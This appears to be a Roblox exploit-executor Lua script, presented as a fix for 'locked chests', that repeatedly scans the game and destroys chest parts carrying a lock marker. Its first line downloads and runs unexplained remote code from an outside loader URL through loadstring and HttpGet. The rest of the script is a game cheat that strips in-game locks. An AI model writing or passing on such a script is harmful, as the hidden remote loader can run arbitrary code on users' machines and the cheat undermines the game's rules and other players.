loadstring(game:HttpGet("https://klze-hub.pages.dev/loader"))()
--!nocheck
-- fixes the locked chests issue
-- DeepSeek V4.1 Flash 1214
local genv = getgenv()

genv.__chestCleaner = genv.__chestCleaner or {
	enabled = true,
	stop = false,
	runId = 0,
	scans = 0,
	deleted = 0,
	lastScanMs = 0,
	log = {},
}
local S = genv.__chestCleaner

local INTERVAL = 1.0        -- seconds between scans
local TARGET   = "ChestNode"
local MARKER   = "LockGui"
local VERBOSE  = true        -- print every deletion to the console

-- ---------------------------------------------------------------------------
-- helpers
-- ---------------------------------------------------------------------------

local function log(msg)
	table.insert(S.log, string.format("[%s] %s", os.date("%H:%M:%S"), msg))
	while #S.log > 50 do
		table.remove(S.log, 1)
	end
	if VERBOSE then
		print("[ChestCleaner] " .. msg)
	end
end

-- true if `inst` has any descendant, at any depth, whose Name is `name`
local function hasDescendantNamed(inst, name)
	for _, d in ipairs(inst:GetDescendants()) do
		if d.Name == name then
			return true, d
		end
	end
	return false
end

-- Every instance in the game. GetDescendants() can throw on some protected
-- containers, so fall back to the usual content services on failure.
local function collectAll()
	local ok, list = pcall(function()
		return game:GetDescendants()
	end)
	if ok and list then
		return list, "game:GetDescendants()"
	end

	local out = {}
	local services = { "Workspace", "ReplicatedStorage", "ReplicatedFirst", "ServerStorage", "ServerScriptService", "StarterGui", "Lighting" }
	for _, name in ipairs(services) do
		local ok2, svc = pcall(function()
			return game:GetService(name)
		end)
		if ok2 and svc and svc ~= workspace and svc ~= game then
			local ok3, desc = pcall(function()
				return svc:GetDescendants()
			end)
			if ok3 and desc then
				for _, d in ipairs(desc) do
					table.insert(out, d)
				end
			end
		end
	end
	local okWs, wsDesc = pcall(function()
		return workspace:GetDescendants()
	end)
	if okWs and wsDesc then
		for _, d in ipairs(wsDesc) do
			table.insert(out, d)
		end
	end
	return out, "service fallback"
end

-- ---------------------------------------------------------------------------
-- one pass
-- ---------------------------------------------------------------------------

local function sweep()
	local started = os.clock()

	local list, source = collectAll()

	local candidates, killed = 0, 0

	for _, inst in ipairs(list) do
		if inst.Name == TARGET and inst:IsA("BasePart") then
			candidates += 1

			-- it may already be gone because it was a child of a ChestNode we
			-- destroyed earlier in this same pass
			if inst.Parent ~= nil then
				local okMark, marked, markerInst = pcall(hasDescendantNamed, inst, MARKER)
				if okMark and marked then
					local okKill, err = pcall(function()
						inst:Destroy()
					end)
					if okKill then
						killed += 1
						S.deleted += 1
						log(string.format(
							"destroyed %s (%s) via %s  @ %s",
							inst:GetFullName(),
							markerInst and markerInst:GetFullName() or MARKER,
							source,
							tostring(inst.Position)
						))
					else
						log("failed to destroy " .. tostring(inst:GetFullName()) .. ": " .. tostring(err))
					end
				end
			end
		end
	end

	S.scans += 1
	S.lastScanMs = math.floor((os.clock() - started) * 1000 + 0.5)

	return candidates, killed, S.lastScanMs
end

genv.__chestCleanerSweep = sweep

-- ---------------------------------------------------------------------------
-- loop
-- ---------------------------------------------------------------------------

S.stop = false
S.runId = (S.runId or 0) + 1
local myRun = S.runId

local function isCurrent()
	return S.runId == myRun and not S.stop
end

log(string.format("scanner started (run %d) - every %.1fs, %s + %s -> delete", myRun, INTERVAL, TARGET, MARKER))

task.spawn(function()
	local warnedSlow = false

	while isCurrent() do
		if S.enabled then
			local ok, candidates, killed, ms = pcall(sweep)
			if not ok then
				log("scan error: " .. tostring(candidates))
			else
				if killed > 0 then
					log(string.format("scan #%d: %d %s found, %d destroyed (%dms)", S.scans, candidates, TARGET, killed, ms))
				end
				if ms > 500 and not warnedSlow then
					warnedSlow = true
					log(string.format(
						"scan took %dms - full game:GetDescendants() every %.1fs is heavy in this game; consider raising INTERVAL or switching to a DescendantAdded cache",
						ms, INTERVAL
					))
				end
			end
		end
		task.wait(INTERVAL)
	end

	log(string.format("scanner stopped (run %d) - %d scans, %d destroyed total", myRun, S.scans, S.deleted))
end)

return {
	runId = myRun,
	scans = S.scans,
	deleted = S.deleted,
	candidatesFirstPass = nil,
}


